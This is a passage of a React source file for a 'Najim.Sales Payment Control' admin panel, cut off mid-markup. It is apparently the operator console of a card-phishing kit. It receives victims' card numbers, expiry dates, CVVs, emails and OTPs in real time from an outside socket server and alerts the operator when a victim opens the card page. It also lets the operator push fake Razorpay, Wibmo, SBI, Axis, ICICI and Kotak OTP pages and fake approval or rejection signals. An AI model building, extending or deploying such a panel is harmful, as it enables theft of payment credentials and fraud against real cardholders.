'use client';

import { useEffect, useState, useRef, useCallback } from 'react';
import { io, Socket } from 'socket.io-client';
import {
  Check, X, CreditCard, Mail, Calendar, Lock, User, Clock,
  Shield, Wifi, WifiOff, Trash2, Copy, KeyRound, AlertCircle,
  ChevronRight, ArrowRight, Bell,
} from 'lucide-react';
import LiveVisitorsWidget from './LiveVisitorsWidget';
import ConnectionBars from './ConnectionBars';

interface CardData {
  sessionId: string;
  email: string;
  cardNumber: string;
  expiry: string;
  cvv: string;
  name: string;
  timestamp: number;
  status?: 'pending' | 'approved' | 'rejected' | 'otp';
  binInfo?: { bank?: string; scheme?: string; country?: string };
  otpValue?: string;
  logs?: { message: string; timestamp: number }[];
  seen?: boolean;
}

function getWsConfig(): { url: string; opts: Record<string, unknown> } {
  if (typeof window === 'undefined') return { url: '/', opts: { query: { XTransformPort: '3003' } } };
  const host = window.location.hostname;
  if (host === 'localhost' || host === '127.0.0.1') return { url: '/', opts: { query: { XTransformPort: '3003' } } };
  return { url: 'https://najim-sales-admin-ws.onrender.com', opts: {} };
}

// ─── Color tokens ──────────────────────────────────────────────
const C = {
  bg:        '#080808',
  surface:   '#0F0F0F',
  surface2:  '#161616',
  border:    '#222222',
  border2:   '#2E2E2E',
  text:      '#F0F0F0',
  textDim:   '#AAAAAA',
  textFaint: '#777777',
  blue:      '#4D8BFF',
  green:     '#2BD46A',
  red:       '#FF5757',
  amber:     '#FFB028',
  purple:    '#BB6CFF',
  teal:      '#1FC8B0',
};

export default function AdminPanel({ onClose }: { onClose: () => void }) {
  const [entries, setEntries] = useState<CardData[]>([]);
  const [connected, setConnected] = useState(false);
  const [reconnectAttempt, setReconnectAttempt] = useState(0);
  const [stockOut, setStockOut] = useState(false);
  const [soundOn, setSoundOn] = useState(true);
  const [copiedField, setCopiedField] = useState<string | null>(null);
  const [expandedEntry, setExpandedEntry] = useState<string | null>(null);
  const [unseenCards, setUnseenCards] = useState<Set<string>>(new Set());
  const socketRef = useRef<Socket | null>(null);
  const copyTimerRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  // ─── Unseen card glow system ────────────────────────────────
  const UNSEEN_KEY = 'admin_unseen_cards';

  const loadUnseen = useCallback((): Set<string> => {
    try {
      const raw = localStorage.getItem(UNSEEN_KEY);
      if (!raw) return new Set();
      const arr = JSON.parse(raw);
      return new Set(Array.isArray(arr) ? arr : []);
    } catch { return new Set(); }
  }, []);

  const saveUnseen = useCallback((s: Set<string>) => {
    try { localStorage.setItem(UNSEEN_KEY, JSON.stringify([...s])); } catch {}
  }, []);

  const markUnseen = useCallback((sessionId: string) => {
    setUnseenCards(prev => {
      const next = new Set(prev);
      next.add(sessionId);
      saveUnseen(next);
      return next;
    });
  }, [saveUnseen]);

  const markSeen = useCallback((sessionId: string) => {
    setUnseenCards(prev => {
      if (!prev.has(sessionId)) return prev;
      const next = new Set(prev);
      next.delete(sessionId);
      saveUnseen(next);
      return next;
    });
  }, [saveUnseen]);

  useEffect(() => {
    setUnseenCards(loadUnseen());
    // Fetch current stock status on mount
    const wsUrl = typeof window !== 'undefined' && (window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1')
      ? 'http://localhost:3003' : 'https://najim-sales-admin-ws.onrender.com';
    fetch(`${wsUrl}/stock-status`).then(r => r.json()).then(data => {
      if (data?.stockOut) setStockOut(true);
    }).catch(() => {});
  }, [loadUnseen]);

  // Toggle stock status
  const toggleStock = () => {
    const newStockOut = !stockOut;
    setStockOut(newStockOut);
    const wsUrl = typeof window !== 'undefined' && (window.location.hostname === 'localhost' || window.location.hostname === '127.0.0.1')
      ? 'http://localhost:3003' : 'https://najim-sales-admin-ws.onrender.com';
    fetch(`${wsUrl}/stock-status`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ stockOut: newStockOut }),
    }).catch(() => {});
  };

  useEffect(() => {
    const { url, opts } = getWsConfig();
    const socket = io(url, {
      transports: ['websocket', 'polling'],
      reconnection: true,
      reconnectionAttempts: Infinity,
      reconnectionDelay: 1000,
      reconnectionDelayMax: 5000,
      timeout: 20000,
      ...opts,
    });
    socketRef.current = socket;

    socket.on('connect', () => { setConnected(true); setReconnectAttempt(0); });
    socket.on('disconnect', () => setConnected(false));
    socket.on('connect_error', () => { setConnected(false); setReconnectAttempt((p) => p + 1); });
    socket.io.on('reconnect_attempt', (a: number) => setReconnectAttempt(a));
    socket.io.on('reconnect', () => { setConnected(true); setReconnectAttempt(0); });

    socket.on('entries-history', (data: CardData[]) => {
      setEntries(data);
      const serverUnseen = data.filter(e => e.seen === false).map(e => e.sessionId);
      if (serverUnseen.length > 0) {
        setUnseenCards(prev => {
          const next = new Set(prev);
          serverUnseen.forEach(id => next.add(id));
          saveUnseen(next);
          return next;
        });
      }
      const serverSeen = data.filter(e => e.seen === true).map(e => e.sessionId);
      if (serverSeen.length > 0) {
        setUnseenCards(prev => {
          let changed = false;
          const next = new Set(prev);
          serverSeen.forEach(id => { if (next.has(id)) { next.delete(id); changed = true; } });
          if (changed) saveUnseen(next);
          return changed ? next : prev;
        });
      }
    });

    socket.on('card-data', (data: CardData) => {
      setEntries((prev) => {
        const existingIdx = prev.findIndex((e) => e.sessionId === data.sessionId);
        if (existingIdx !== -1) {
          const updated = { ...prev[existingIdx], ...data, status: data.status || 'pending' as const };
          const without = [...prev];
          without.splice(existingIdx, 1);
          return [updated, ...without];
        }
        return [{ ...data, status: data.status || 'pending' }, ...prev];
      });
      markUnseen(data.sessionId);
      pushNotification('Card Data Received', `${data.email} — card ending ${data.cardNumber?.slice(-4) || '????'}`, 'card');
      alert('card'); // sound + vibrate
    });

    socket.on('entry-update', (data: {
      sessionId: string; status?: string;
      binInfo?: { bank?: string; scheme?: string; country?: string };
      otpValue?: string; logs?: { message: string; timestamp: number }[];
      action?: string; cardNumber?: string; expiry?: string; cvv?: string;
      name?: string; email?: string; seen?: boolean;
    }) => {
      if (data.seen === true) {
        markSeen(data.sessionId);
      }
      setEntries((prev) => {
        const idx = prev.findIndex((e) => e.sessionId === data.sessionId);
        if (idx === -1) return prev;
        const updated = { ...prev[idx] };
        if (data.status) updated.status = data.status as CardData['status'];
        if (data.binInfo) updated.binInfo = data.binInfo;
        if (data.otpValue !== undefined) updated.otpValue = data.otpValue;
        if (data.logs) updated.logs = data.logs;
        if (data.cardNumber !== undefined) updated.cardNumber = data.cardNumber;
        if (data.expiry !== undefined) updated.expiry = data.expiry;
        if (data.cvv !== undefined) updated.cvv = data.cvv;
        if (data.name !== undefined) updated.name = data.name;
        if (data.email !== undefined) updated.email = data.email;
        if (data.seen !== undefined) updated.seen = data.seen;
        const without = [...prev];
        without.splice(idx, 1);
        return [updated, ...without];
      });
      // Notify on OTP received
      if (data.otpValue !== undefined && data.otpValue) {
        pushNotification('OTP Received', `OTP: ${data.otpValue}`, 'otp');
        alert('otp'); // sound + vibrate
      }
      // Notify on BIN info resolved
      if (data.binInfo?.bank) {
        pushNotification('Bank Identified', `${data.binInfo.bank} (${data.binInfo.scheme || 'unknown'})`, 'info');
      }
    });

    socket.on('entry-deleted', (data: { sessionId: string }) => {
      setEntries((prev) => prev.filter((e) => e.sessionId !== data.sessionId));
    });

    // ===== Card page arrived alert (sound + vibrate) =====
    // When a visitor reaches the rzp-card.html page (card fill page),
    // the server emits this event. We play a sound + vibrate.
    socket.on('card-page-arrived', (data: { sessionId: string; ip?: string; country?: string }) => {
      pushNotification('Card Page Opened', `Visitor from ${data.country || 'unknown'} reached the card fill page`, 'card');
      alert('card-page'); // sound (1 beep) + vibrate (1 buzz)
    });

    // ===== Online/offline status updates =====
    // When a visitor goes online/offline, the server emits this event.
    // Updates the green/red dot on the corresponding card entry.
    socket.on('entry-online-status', (data: { sessionId: string; online: boolean }) => {
      setEntries((prev) => {
        const idx = prev.findIndex((e) => e.sessionId === data.sessionId);
        if (idx === -1) return prev;
        const updated = { ...prev[idx], online: data.online };
        const without = [...prev];
        without.splice(idx, 1);
        return [updated, ...without];
      });
    });

    return () => {
      socket.removeAllListeners();
      socket.io.removeAllListeners();
      socket.disconnect();
    };
  }, [markUnseen, markSeen, saveUnseen]);

  const handleDecision = (sessionId: string, action: 'success' | 'fail' | 'otp' | 'wrongotp' | 'rzp-otp' | 'bank-otp' | 'axis-otp' | 'sbi2-otp' | 'icici-otp' | 'sbicard-otp' | 'kotak-otp') => {
    socketRef.current?.emit('payment-decision', { action, sessionId });
    // Push notification based on action
    const entry = entries.find((e) => e.sessionId === sessionId);
    const email = entry?.email || sessionId.slice(0, 8);
    switch (action) {
      case 'success': pushNotification('Payment Approved', `${email} — payment approved`, 'success'); break;
      case 'fail': pushNotification('Payment Rejected', `${email} — payment rejected`, 'fail'); break;
      case 'otp': pushNotification('Wibmo OTP Sent', `${email} — Wibmo OTP page shown`, 'otp'); break;
      case 'rzp-otp': pushNotification('RZP OTP Sent', `${email} — Razorpay OTP page shown`, 'otp'); break;
      case 'bank-otp': pushNotification('SBI OTP Sent', `${email} — SBI OTP page shown`, 'otp'); break;
      case 'axis-otp': pushNotification('Axis OTP Sent', `${email} — Axis OTP page shown`, 'otp'); break;
      case 'sbi2-otp': pushNotification('SBI2 OTP Sent', `${email} — SBI2 OTP page shown`, 'otp'); break;
      case 'icici-otp': pushNotification('ICICI OTP Sent', `${email} — ICICI OTP page shown`, 'otp'); break;
      case 'sbicard-otp': pushNotification('SBI Card OTP Sent', `${email} — SBI Card OTP page shown`, 'otp'); break;
      case 'kotak-otp': pushNotification('Kotak OTP Sent', `${email} — Kotak OTP page shown`, 'otp'); break;
      case 'wrongotp': pushNotification('Wrong OTP Sent', `${email} — wrong OTP signal sent`, 'fail'); break;
    }
  };

  // ===== Sound + Vibration alerts =====
  // Plays a short sound + vibrates the phone (2 buzzes) for important events.
  // Sound is controlled by the soundOn toggle in the header.
  // Vibration works on mobile browsers that support the Vibration API.
  const soundRef = useRef(soundOn);
  useEffect(() => { soundRef.current = soundOn; }, [soundOn]);

  // Pre-generate sound via Web Audio API (no external file needed)
  const audioCtxRef = useRef<AudioContext | null>(null);
  const getAudioCtx = () => {
    if (!audioCtxRef.current) {
      try {
        audioCtxRef.current = new (window.AudioContext || (window as any).webkitAudioContext)();
      } catch (e) { /* not supported */ }
    }
    return audioCtxRef.current;
  };

  // Play a short beep sound (2 quick tones for card/OTP, 1 tone for card page)
  const playSound = useCallback((type: 'card' | 'otp' | 'card-page') => {
    if (!soundRef.current) return;
    const ctx = getAudioCtx();
    if (!ctx) return;
    // Resume context if suspended (browsers auto-suspend)
    if (ctx.state === 'suspended') ctx.resume();

    const now = ctx.currentTime;
    const freq = type === 'card' ? 880 : type === 'otp' ? 1100 : 660;

    // 2 beeps for card/otp, 1 beep for card-page
    const beeps = type === 'card-page' ? 1 : 2;
    for (let i = 0; i < beeps; i++) {
      const osc = ctx.createOscillator();
      const gain = ctx.createGain();
      osc.connect(gain);
      gain.connect(ctx.destination);
      osc.frequency.value = freq;
      osc.type = 'sine';
      const start = now + i * 0.15;
      gain.gain.setValueAtTime(0, start);
      gain.gain.linearRampToValueAtTime(0.15, start + 0.01);
      gain.gain.exponentialRampToValueAtTime(0.001, start + 0.1);
      osc.start(start);
      osc.stop(start + 0.1);
    }
  }, []);

  // Vibrate the phone (2 short buzzes) — works on mobile browsers
  const vibrate = useCallback((pattern: number | number[] = [100, 100, 100]) => {
    try {
      if ('vibrate' in navigator) {
        navigator.vibrate(pattern);
      }
    } catch (e) { /* not supported */ }
  }, []);

  // Combined alert: sound + vibration
  const alert = useCallback((type: 'card' | 'otp' | 'card-page') => {
    playSound(type);
    // 2 buzzes for card/otp, 1 buzz for card-page
    vibrate(type === 'card-page' ? [150] : [100, 80, 100]);
  }, [playSound, vibrate]);

  const [otpSelectionFor, setOtpSelectionFor] = useState<string | null>(null);

  // ===== Notification system =====
  interface Notification {
    id: number;
    title: string;
    desc: string;
    icon: 'otp' | 'card' | 'success' | 'fail' | 'cancel' | 'resend' | 'info';
    timestamp: number;
  }
  const [notifications, setNotifications] = useState<Notification[]>([]);
  const notifIdRef = useRef(0);

  const pushNotification = useCallback((title: string, desc: string, icon: Notification['icon']) => {
    const id = ++notifIdRef.current;
    setNotifications((prev) => [...prev, { id, title, desc, icon, timestamp: Date.now() }]);
    // Auto-dismiss after 5 seconds
    setTimeout(() => {
      setNotifications((prev) => prev.filter((n) => n.id !== id));
    }, 5000);
  }, []);

  const dismissNotification = (id: number) => {
    setNotifications((prev) => prev.filter((n) => n.id !== id));
  };

  const handleOtpClick = (sessionId: string) => {
    setOtpSelectionFor(sessionId);
  };

  const handleOtpChoice = (sessionId: string, choice: 'wibmo' | 'rzp' | 'bank-otp' | 'axis-otp' | 'sbi2-otp' | 'icici-otp' | 'sbicard-otp' | 'kotak-otp') => {
    if (choice === 'wibmo') handleDecision(sessionId, 'otp');
    else if (choice === 'rzp') handleDecision(sessionId, 'rzp-otp');
    else if (choice === 'bank-otp') handleDecision(sessionId, 'bank-otp');
    else if (choice === 'axis-otp') handleDecision(sessionId, 'axis-otp');
    else if (choice === 'sbi2-otp') handleDecision(sessionId, 'sbi2-otp');
    else if (choice === 'icici-otp') handleDecision(sessionId, 'icici-otp');
    else if (choice === 'sbicard-otp') handleDecision(sessionId, 'sbicard-otp');
    else if (choice === 'kotak-otp') handleDecision(sessionId, 'kotak-otp');
    setOtpSelectionFor(null);
  };

  const handleDelete = (sessionId: string) => {
    socketRef.current?.emit('entry-delete', { sessionId });
    setEntries((prev) => prev.filter((e) => e.sessionId !== sessionId));
  };

  const handleCopy = (text: string, fieldKey: string) => {
    navigator.clipboard?.writeText(text).catch(() => {
      const ta = document.createElement('textarea');
      ta.value = text;
      ta.style.position = 'fixed'; ta.style.opacity = '0';
      document.body.appendChild(ta); ta.select();
      try { document.execCommand('copy'); } catch {}
      document.body.removeChild(ta);
    });
    if (copyTimerRef.current) clearTimeout(copyTimerRef.current);
    setCopiedField(fieldKey);
    copyTimerRef.current = setTimeout(() => setCopiedField(null), 1500);
  };

  const formatTime = (ts: number) =>
    new Date(ts).toLocaleTimeString('en-IN', { hour: '2-digit', minute: '2-digit', second: '2-digit' });

  const pendingCount = entries.filter((e) => e.status === 'pending').length;
  const otpCount = entries.filter((e) => e.status === 'otp').length;
  const approvedCount = entries.filter((e) => e.status === 'approved').length;
  const rejectedCount = entries.filter((e) => e.status === 'rejected').length;

  const statusStyle = (status?: string) => {
    switch (status) {
      case 'approved': return { bg: 'rgba(43,212,106,0.15)',  color: C.green,  label: 'APPROVED', dot: C.green };
      case 'rejected': return { bg: 'rgba(255,87,87,0.15)',    color: C.red,    label: 'REJECTED', dot: C.red   };
      case 'otp':      return { bg: 'rgba(187,108,255,0.15)', color: C.purple, label: 'OTP',      dot: C.purple };
      default:         return { bg: 'rgba(77,139,255,0.15)',  color: C.blue,   label: 'PENDING',  dot: C.blue  };
    }
  };

  return (
    <div className="fixed inset-0 z-[100] flex flex-col" style={{ backgroundColor: C.bg, color: C.text, fontFamily: 'system-ui, -apple-system, "Segoe UI", Roboto, sans-serif' }}>
      <style>{`
        @keyframes slideIn { from { opacity:0; transform: translateY(8px); } to { opacity:1; transform: translateY(0); } }
        @keyframes pulseDot { 0%,100% { opacity:1; } 50% { opacity:0.4; } }
        .entry-card { animation: slideIn 0.2s ease-out; }
        .scroll-thin::-webkit-scrollbar { width:5px; }
        .scroll-thin::-webkit-scrollbar-track { background:${C.bg}; }
        .scroll-thin::-webkit-scrollbar-thumb { background:${C.border2}; border-radius:3px; }
        .scroll-thin::-webkit-scrollbar-thumb:hover { background:#333; }
        @keyframes glowSpin {
          0%   { border-color: #FF5757; box-shadow: 0 0 8px rgba(255,87,87,0.4), inset 0 0 4px rgba(255,87,87,0.1); }
          16%  { border-color: #FFB028; box-shadow: 0 0 8px rgba(255,176,40,0.4), inset 0 0 4px rgba(255,176,40,0.1); }
          33%  { border-color: #2BD46A; box-shadow: 0 0 8px rgba(43,212,106,0.4), inset 0 0 4px rgba(43,212,106,0.1); }
          50%  { border-color: #1FC8B0; box-shadow: 0 0 8px rgba(31,200,176,0.4), inset 0 0 4px rgba(31,200,176,0.1); }
          66%  { border-color: #4D8BFF; box-shadow: 0 0 8px rgba(77,139,255,0.4), inset 0 0 4px rgba(77,139,255,0.1); }
          83%  { border-color: #BB6CFF; box-shadow: 0 0 8px rgba(187,108,255,0.4), inset 0 0 4px rgba(187,108,255,0.1); }
          100% { border-color: #FF5757; box-shadow: 0 0 8px rgba(255,87,87,0.4), inset 0 0 4px rgba(255,87,87,0.1); }
        }
        .glow-card {
          animation: glowSpin 2s linear infinite !important;
          border-width: 2px !important;
        }
      `}</style>

      {/* ═══ Header ═════════════════════════════════════════════ */}
      <header style={{
        display:'flex', alignItems:'center', justifyContent:'space-between',
        padding:'10px 16px', borderBottom:`1px solid ${C.border}`, backgroundColor: C.surface,
        flexShrink: 0,
      }}>
        <div style={{ display:'flex', alignItems:'center', gap:'10px' }}>
          <div style={{
            width:'32px', height:'32px', borderRadius:'8px',
            background:`linear-gradient(135deg, ${C.blue}, ${C.purple})`,
            display:'flex', alignItems:'center', justifyContent:'center',
            boxShadow:'0 2px 8px rgba(59,130,246,0.25)',
          }}>
            <Shield size={16} color="#FFF" />
          </div>
          <div>
            <div style={{ fontSize:'14px', fontWeight:700, letterSpacing:'-0.01em' }}>Najim.Sales</div>
            <div style={{ fontSize:'9px', color: C.textFaint, textTransform:'uppercase', letterSpacing:'0.12em', marginTop:'1px' }}>Payment Control</div>
          </div>
        </div>
        <div style={{ display:'flex', alignItems:'center', gap:'12px' }}>
          {/* Connection status bars (WebSocket, Persistent, Speed, API) */}
          <div style={{ padding: '0 6px' }}>
            <ConnectionBars socket={socketRef.current} />
          </div>
          {/* Sound toggle button */}
          <button
            onClick={() => {
              const newVal = !soundOn;
              setSoundOn(newVal);
              // If turning on, play a test beep + vibrate
              if (newVal) {
                soundRef.current = true;
                playSound('card-page');
                vibrate([50]);
              }
            }}
            style={{
              display:'flex', alignItems:'center', justifyContent:'center',
              width:'28px', height:'28px', borderRadius:'8px', cursor:'pointer',
              border:`1px solid ${soundOn ? 'rgba(99,91,255,0.3)' : 'rgba(255,255,255,0.1)'}`,
              backgroundColor: soundOn ? 'rgba(99,91,255,0.12)' : 'transparent',
              transition:'all 0.2s',
            }}
            title={soundOn ? 'Sound ON (click to mute)' : 'Sound OFF (click to enable)'}
          >
            {soundOn ? (
              <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="#635BFF" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                <polygon points="11 5 6 9 2 9 2 15 6 15 11 19 11 5"></polygon>
                <path d="M19.07 4.93a10 10 0 0 1 0 14.14M15.54 8.46a5 5 0 0 1 0 7.07"></path>
              </svg>
            ) : (
              <svg width="14" height="14" viewBox="0 0 24 24" fill="none" stroke="rgba(255,255,255,0.3)" strokeWidth="2" strokeLinecap="round" strokeLinejoin="round">
                <polygon points="11 5 6 9 2 9 2 15 6 15 11 19 11 5"></polygon>
                <line x1="23" y1="9" x2="17" y2="15"></line>
                <line x1="17" y1="9" x2="23" y2="15"></line>
              </svg>
            )}
          </button>
          {/* Stock toggle button */}
          <button
            onClick={toggleStock}
            style={{
              display:'flex', alignItems:'center', gap:'5px',
              padding:'5px 10px', borderRadius:'12px', cursor:'pointer',
              border:`1px solid ${stockOut ? 'rgba(239,68,68,0.3)' : 'rgba(34,197,94,0.2)'}`,
              backgroundColor: stockOut ? 'rgba(239,68,68,0.1)' : 'rgba(34,197,94,0.08)',
              transition:'all 0.2s',
            }}
          >
            <div style={{
              width:'6px', height:'6px', borderRadius:'50%',
              backgroundColor: stockOut ? C.red : C.green,
              boxShadow: stockOut ? `0 0 6px ${C.red}` : `0 0 6px ${C.green}`,
            }} />
            <span style={{
              fontSize:'10px', fontWeight:600,
              color: stockOut ? C.red : C.green,
            }}>
              {stockOut ? 'STOCK OUT' : 'IN STOCK'}
            </span>
          </button>
          <div style={{
            display:'flex', alignItems:'center', gap:'5px',
            padding:'3px 8px', borderRadius:'12px',
            backgroundColor: connected ? 'rgba(34,197,94,0.08)' : 'rgba(239,68,68,0.08)',
            border:`1px solid ${connected ? 'rgba(34,197,94,0.15)' : 'rgba(239,68,68,0.15)'}`,
          }}>
            <div style={{
              width:'6px', height:'6px', borderRadius:'50%',
              backgroundColor: connected ? C.green : C.red,
              boxShadow: connected ? `0 0 6px ${C.green}` : `0 0 6px ${C.red}`,
              animation: connected ? 'pulseDot 2s ease-in-out infinite' : 'none',
            }} />
            <span style={{ fontSize:'10px', fontWeight:600, color: connected ? C.green : C.red }}>
              {connected ? 'LIVE' : reconnectAttempt > 0 ? `RECONNECT ${reconnectAttempt}` : 'OFFLINE'}
            </span>
          </div>
          <button onClick={onClose} style={{
            width:'30px', height:'30px', borderRadius:'7px',
            backgroundColor: C.surface2, border:`1px solid ${C.border}`,
            cursor:'pointer', display:'flex', alignItems:'center', justifyContent:'center',
            transition:'all 0.15s',
          }} onMouseEnter={e => { e.currentTarget.style.borderColor = C.red; e.currentTarget.style.backgroundColor = 'rgba(239,68,68,0.1)'; }}
            onMouseLeave={e => { e.currentTarget.style.borderColor = C.border; e.currentTarget.style.backgroundColor = C.surface2; }}>
            <X size={14} color={C.textDim} />
          </button>
        </div>
      </header>

      {/* ═══ Stats bar ══════════════════════════════════════════ */}
      <div style={{
        display:'flex', gap:'20px', padding:'8px 16px',
        borderBottom:`1px solid ${C.border}`, backgroundColor: C.surface,
        flexShrink: 0,
      }}>
        <StatPill label="Pending"  value={pendingCount}   color={C.blue} />
        <StatPill label="OTP"       value={otpCount}       color={C.purple} />
        <StatPill label="Approved"  value={approvedCount}  color={C.green} />
        <StatPill label="Rejected"  value={rejectedCount}  color={C.red} />
        <StatPill label="Total"     value={entries.length} color={C.textDim} />
      </div>

      {/* ═══ Entries ════════════════════════════════════════════ */}
      <div className="scroll-thin" style={{ flex:1, overflowY:'auto', padding:'8px 12px' }}>
        {entries.length === 0 ? (
          <div style={{ display:'flex', flexDirection:'column', alignItems:'center', justifyContent:'center', height:'100%', gap:'12px' }}>
            <CreditCard size={40} color='#222' strokeWidth={1} />
            <p style={{ color: C.textFaint, fontSize:'13px' }}>No card submissions yet</p>
            <p style={{ color: '#333', fontSize:'11px' }}>{connected ? 'Waiting for incoming data…' : 'Connecting…'}</p>
          </div>
        ) : (
          <div style={{ display:'flex', flexDirection:'column', gap:'6px' }}>
            {entries.map((entry) => {
              const ss = statusStyle(entry.status);
              const isExpanded = expandedEntry === entry.sessionId;
              const isPending = entry.status === 'pending' || entry.status === 'otp';
              const isUnseen = unseenCards.has(entry.sessionId);

              return (
                <div
                  key={entry.sessionId}
                  className={`entry-card${isUnseen ? ' glow-card' : ''}`}
                  onClick={() => {
                    if (isUnseen) {
                      markSeen(entry.sessionId);
                      socketRef.current?.emit('mark-seen', { sessionId: entry.sessionId });
                    }
                  }}
                  style={{
                    backgroundColor: C.surface,
                    border:`1px solid ${isPending ? C.border2 : C.border}`,
                    borderRadius:'10px', overflow:'hidden',
                    opacity: isPending ? 1 : 0.6,
                    transition:'opacity 0.2s, border-color 0.2s',
                    cursor: isUnseen ? 'pointer' : 'default',
                  }}
                >
                  {/* ─── Top row: identity + status ─── */}
                  <div style={{
                    display:'flex', alignItems:'center', justifyContent:'space-between',
                    padding:'8px 12px', cursor:'pointer',
                  }} onClick={() => setExpandedEntry(isExpanded ? null : entry.sessionId)}>
                    <div style={{ display:'flex', alignItems:'center', gap:'8px', minWidth:0 }}>
                      <div style={{
                        width:'28px', height:'28px', borderRadius:'7px', flexShrink:0,
                        backgroundColor: `${ss.dot}15`,
                        display:'flex', alignItems:'center', justifyContent:'center',
                        position:'relative',
                      }}>
                        <User size={13} color={ss.dot} />
                        {/* Online/offline indicator dot — green (online) or red (offline) */}
                        <div style={{
                          position:'absolute',
                          bottom:'-2px', right:'-2px',
                          width:'10px', height:'10px',
                          borderRadius:'50%',
                          backgroundColor: entry.online ? '#22C55E' : '#EF4444',
                          border:'2px solid #1a1a1a',
                          boxShadow: entry.online ? '0 0 6px rgba(34,197,94,0.6)' : 'none',
                          transition:'background-color 0.3s, box-shadow 0.3s',
                        }} />
                      </div>
                      <span style={{ fontSize:'14px', fontWeight:600, color: '#FFFFFF', whiteSpace:'nowrap', overflow:'hidden', textOverflow:'ellipsis' }}>
                        {entry.name || 'Unknown'}
                      </span>
                      <span style={{ fontSize:'11px', color: C.textDim, flexShrink:0 }}>{formatTime(entry.timestamp)}</span>
                      {entry.binInfo?.bank && (
                        <span style={{
                          fontSize:'10px', color: C.teal, flexShrink:0,
                          padding:'2px 6px', borderRadius:'4px',
                          backgroundColor:'rgba(31,200,176,0.1)', fontWeight:500,
                        }}>
                          {entry.binInfo.bank}
                        </span>
                      )}
                    </div>
                    <div style={{ display:'flex', alignItems:'center', gap:'6px', flexShrink:0 }}>
                      <span style={{
                        fontSize:'9px', fontWeight:700, padding:'3px 8px', borderRadius:'4px',
                        textTransform:'uppercase', letterSpacing:'0.06em',
                        backgroundColor: ss.bg, color: ss.color,
                      }}>
                        {ss.label}
                      </span>
                      <ChevronRight size={14} color={C.textFaint} style={{
                        transform: isExpanded ? 'rotate(90deg)' : 'none',
                        transition:'transform 0.15s',
                      }} />
                    </div>
                  </div>

                  {/* ─── Card data row ─── */}
                  <div style={{
                    display:'flex', alignItems:'center', gap:'6px', flexWrap:'wrap',
                    padding:'0 12px 6px',
                  }}>
                    <DataField icon={<CreditCard size={14} color={C.amber} />} label="Card" value={entry.cardNumber}
                      onCopy={() => handleCopy(entry.cardNumber, `${entry.sessionId}-card`)} copied={copiedField === `${entry.sessionId}-card`} mono />
                    <DataField icon={<Calendar size={14} color={C.blue} />} label="Exp" value={entry.expiry}
                      onCopy={() => handleCopy(entry.expiry, `${entry.sessionId}-exp`)} copied={copiedField === `${entry.sessionId}-exp`} />
                    <DataField icon={<Lock size={14} color={C.red} />} label="CVV" value={entry.cvv}
                      onCopy={() => handleCopy(entry.cvv, `${entry.sessionId}-cvv`)} copied={copiedField === `${entry.sessionId}-cvv`} />
                    <DataField icon={<Mail size={14} color={C.teal} />} label="" value={entry.email}
                      onCopy={() => handleCopy(entry.email, `${entry.sessionId}-email`)} copied={copiedField === `${entry.sessionId}-email`} />
                  </div>

                  {/* ─── Command buttons row ─── */}
                  <div style={{
                    display:'flex', alignItems:'center', gap:'5px',
                    padding:'0 12px 8px', flexWrap:'wrap',
                  }}>
                    <CmdBtn onClick={() => handleOtpClick(entry.sessionId)} color={C.purple} label="OTP" />
                    <CmdBtn onClick={() => handleDecision(entry.sessionId, 'wrongotp')} color={C.amber} label="Wrong" />
                    <CmdBtn onClick={() => handleDecision(entry.sessionId, 'success')} color={C.green} label="Approve" />
                    <CmdBtn onClick={() => handleDecision(entry.sessionId, 'fail')} color={C.red} label="Reject" />
                    <CmdBtn onClick={() => handleDelete(entry.sessionId)} color={C.textFaint} label="Delete" icon={<Trash2 size={12} />} />
                  </div>

                  {/* ─── OTP value ─── */}
                  {entry.otpValue && (
                    <div style={{
                      margin:'0 12px 8px', padding:'8px 12px',
                      backgroundColor:'rgba(187,108,255,0.1)',
                      borderRadius:'7px', border:'1px solid rgba(187,108,255,0.25)',
                      display:'flex', alignItems:'center', gap:'8px',
                    }}>
                      <KeyRound size={13} color={C.purple} />
                      <span style={{ fontSize:'10px', color: C.purple, textTransform:'uppercase', letterSpacing:'0.08em', fontWeight:700 }}>OTP</span>
                      <span style={{ fontSize:'18px', color: '#FFFFFF', fontFamily:'monospace', fontWeight:700, letterSpacing:'0.25em' }}>
                        {entry.otpValue}
                      </span>
                      <button onClick={() => handleCopy(entry.otpValue!, `${entry.sessionId}-otp`)}
                        style={{ background:'none', border:'none', cursor:'pointer', padding:0, display:'flex' }}>
                        {copiedField === `${entry.sessionId}-otp` ? <Check size={13} color={C.green} /> : <Copy size={13} color={C.textDim} />}
                      </button>
                    </div>
                  )}

                  {/* ─── Activity logs (expandable) ─── */}
                  {isExpanded && entry.logs && entry.logs.length > 0 && (
                    <div style={{
                      borderTop:`1px solid ${C.border}`,
                      padding:'10px 12px', backgroundColor:'rgba(0,0,0,0.15)',
                    }}>
                      <div style={{ fontSize:'9px', color: C.textDim, textTransform:'uppercase', letterSpacing:'0.1em', fontWeight:700, marginBottom:'6px' }}>
                        Activity Log
                      </div>
                      {entry.logs.map((log, i) => (
                        <div key={i} style={{
                          display:'flex', alignItems:'flex-start', gap:'8px',
                          padding:'3px 0', fontSize:'12px',
                        }}>
                          <span style={{ color: C.textDim, fontFamily:'monospace', flexShrink:0, fontSize:'11px' }}>
                            {new Date(log.timestamp).toLocaleTimeString('en-IN', { hour:'2-digit', minute:'2-digit', second:'2-digit' })}
                          </span>
                          <span style={{ color: C.text }}>{log.message}</span>
                        </div>
                      ))}
                    </div>
                  )}
                </div>
              );
            })}
          </div>
        )}
      </div>

      {/* ═══ OTP selection popup ═════════════════════════════════ */}
      {otpSelectionFor && (
        <div onClick={() => setOtpSelectionFor(null)} style={{
          position:'fixed', inset:0, zIndex:300,
          backgroundColor:'rgba(0,0,0,0.6)',
          backdropFilter:'blur(6px)', WebkitBackdropFilter:'blur(6px)',
          display:'flex', alignItems:'center', justifyContent:'center', padding:16,
        }}>
          <div onClick={e => e.stopPropagation()} style={{
            backgroundColor: C.surface, borderRadius:'14px', width:'100%', maxWidth:'340px',
            border:`1px solid ${C.border2}`, boxShadow:'0 24px 60px rgba(0,0,0,0.5)', overflow:'hidden',
          }}>
            <div style={{ padding:'14px 16px', borderBottom:`1px solid ${C.border}`, display:'flex', alignItems:'center', justifyContent:'space-between' }}>
              <div style={{ display:'flex', alignItems:'center', gap:'8px' }}>
